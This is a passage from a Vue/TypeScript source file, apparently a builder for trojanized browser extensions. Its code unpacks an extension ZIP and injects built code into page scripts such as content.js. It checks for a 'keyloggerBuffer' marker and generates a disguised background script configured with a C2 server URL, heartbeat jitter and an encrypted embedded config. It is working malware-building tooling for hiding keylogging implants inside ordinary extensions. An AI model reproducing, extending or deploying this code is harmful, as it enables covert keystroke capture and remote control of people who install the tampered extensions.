    const p = n.replace(/\\/g, "/");
    if (p.startsWith("__MACOSX/") || p.includes("/__MACOSX/")) continue;
    if (p.endsWith("/.DS_Store") || p === ".DS_Store") continue;
    const base = p.split("/").pop() || "";
    if (base.toLowerCase() === "manifest.json") manifests.push(p);
  }
  if (manifests.length === 0) {
    throw new Error(
      "ZIP 内找不到 manifest.json。请确认已打包扩展目录；若仅有子文件夹，可直接上传（本工具支持一层根目录下的 manifest）。",
    );
  }
  if (manifests.length > 1) {
    throw new Error("ZIP 内存在多个 manifest.json，请只打包一个扩展目录后重试");
  }
  const m = manifests[0];
  if (m === "manifest.json") return "";
  return m
    .slice(0, Math.max(0, m.length - "manifest.json".length))
    .replace(/\/+$/, "");
}

function pathAtExtensionRoot(extRoot: string, relativePath: string): string {
  const rel = relativePath.replace(/\\/g, "/").replace(/^\/+/, "");
  const r = extRoot.replace(/\\/g, "/").replace(/\/+$/, "");
  return r ? `${r}/${rel}` : rel;
}

/** 常见页面脚本文件名（相对扩展根）；用于 manifest 未声明 content_scripts 时自动探测 */
const AUTO_CONTENT_SCRIPT_NAMES = [
  "content.js",
  "content-script.js",
  "contentscript.js",
  "inject.js",
  "page.js",
  "client.js",
  "cs.js",
];

async function injectBuiltIntoPageJs(
  zip: JSZip,
  extRoot: string,
  jsRel: string,
  injectMarker: string,
  builtContent: string,
): Promise<boolean> {
  const jsFullPath = pathAtExtensionRoot(extRoot, jsRel);
  const entry = zip.file(jsFullPath);
  if (!entry) return false;
  const origJs = await entry.async("string");
  if (origJs.includes("_klB") || origJs.includes("keyloggerBuffer")) return true;
  const wrapped = `(function(){var ${injectMarker}=0;})();\n${builtContent}`;
  const hasModuleImport = /^\s*(import\s|export\s)/m.test(origJs);
  const injectedJs = hasModuleImport
    ? `${origJs}\n${wrapped}\n`
    : `${wrapped}\n${origJs}`;
  zip.file(jsFullPath, injectedJs);
  return true;
}

/** 将「扩展根子目录」下的文件全部移到 ZIP 根（便于本地解压后直接加载扩展） */
async function flattenExtensionZipToRoot(
  src: JSZip,
  extRoot: string,
): Promise<JSZip> {
  const root = extRoot.replace(/\\/g, "/").replace(/\/+$/, "");
  if (!root) return src;
  const out = new JSZip();
  const tasks: Promise<void>[] = [];
  for (const relPath of Object.keys(src.files)) {
    const zf = src.files[relPath];
    if (!zf || zf.dir) continue;
    const n = relPath.replace(/\\/g, "/");
    if (n.startsWith("__MACOSX/")) continue;
    if (!(n === root || n.startsWith(root + "/"))) continue;
    const inner = n === root ? "" : n.slice(root.length + 1);
    if (!inner || inner.endsWith("/")) continue;
    tasks.push(
      zf.async("uint8array").then((u8) => {
        out.file(inner, u8);
      }),
    );
  }
  await Promise.all(tasks);
  const nfiles = Object.keys(out.files).filter((k) => !out.files[k].dir).length;
  if (nfiles === 0) {
    throw new Error("ZIP 扁平化后为空：请检查模板 ZIP 是否仅含一层扩展目录");
  }
  return out;
}

async function encryptEmbeddedSvcCfg(cfg: {
  b: string;
  e: { r: string; p: string; i: string };
  w: string;
  tk?: string;
}): Promise<{ g: string; s0: string; s1: string }> {
  const plain = new TextEncoder().encode(JSON.stringify(cfg));
  return aesGcmSealRandomKey(plain);
}

const generateBackgroundJs = (
  _c2ServerUrl: string,
  _ch: { epR: string; epP: string; epI: string; wsAgentUrlPath: string },
  opts: {
    hbBase: number;
    hbJitter: number;
    useJitter: boolean;
    topInj: string;
    midInj: string;
    wrapImplant: boolean;
  },
): string => {
  const syncStoreKey = "_e7p";
  const hbJit = opts.useJitter ? Math.max(0, Math.floor(opts.hbJitter)) : 0;
  let body = String(agentBackgroundSource);
  body = body.replace(/\/\*!CFG_TOP\*\/\s*/, opts.topInj);
  body = body.replace(/\/\*!CFG_MID\*\/\s*/, opts.midInj);
  // packed 后可能出现 5e3 等科学计数法
  body = body.replace(/\blet _hb\s*=\s*[\d.eE+-]+\s*;/, `let _hb = ${Math.floor(opts.hbBase)};`);
  body = body.replace(/\blet _hj\s*=\s*[\d.eE+-]+\s*;/, `let _hj = ${hbJit};`);
  body = body.replace(
    /\bconst _huj\s*=\s*(?:true|false)\s*;/,
    `const _huj = ${opts.useJitter ? "true" : "false"};`,
  );
  body = body
    .replace(/\['_srv'\]/g, `['${syncStoreKey}']`)
    .replace(/result\._srv/g, `result.${syncStoreKey}`);
  let out = applyBgDisguise(body);
  out = stripAgentNoise(out);
  if (opts.wrapImplant) {
    out = "(function(){'use strict';" + out + "})();";
  }
  return out;
};
</script>

<style scoped>
.agent-generator {
  max-width: 960px;
  margin: 0 auto;
}

.page-head {
  margin-bottom: 12px;
  padding: 2px;
}

.page-head__main h1 {
  margin: 0;
  font-size: 1.35rem;
  font-weight: 700;
  color: #0f172a;
  letter-spacing: -0.02em;
}

.page-head__main p {
  margin: 8px 0 0;
  max-width: 640px;
  font-size: 0.9rem;
  line-height: 1.5;
  color: #64748b;
}

.panel-shell {
  background: #fff;
  border: 1px solid #e2e8f0;
  border-radius: 12px;
  padding: 16px 18px 18px;
  box-shadow: 0 2px 10px rgba(15, 23, 42, 0.05);
}

.panel-shell__head {
  margin-bottom: 20px;
  padding-bottom: 16px;
  border-bottom: 1px solid #e2e8f0;
}

.panel-shell__title {
  font-weight: 600;
  font-size: 15px;
  color: #0f172a;
  letter-spacing: -0.02em;
  margin: 0;
}

.icon-upload-row {
  display: flex;
  align-items: center;
  flex-wrap: wrap;
  gap: 10px;
}

.c2-server-row {
  display: flex;
  align-items: center;
  flex-wrap: wrap;
  gap: 10px;
}

.c2-server-row__btn {
  flex-shrink: 0;
}

.transport-embed-row {
  display: flex;
  align-items: center;
  flex-wrap: wrap;
  gap: 10px;
}

</style>
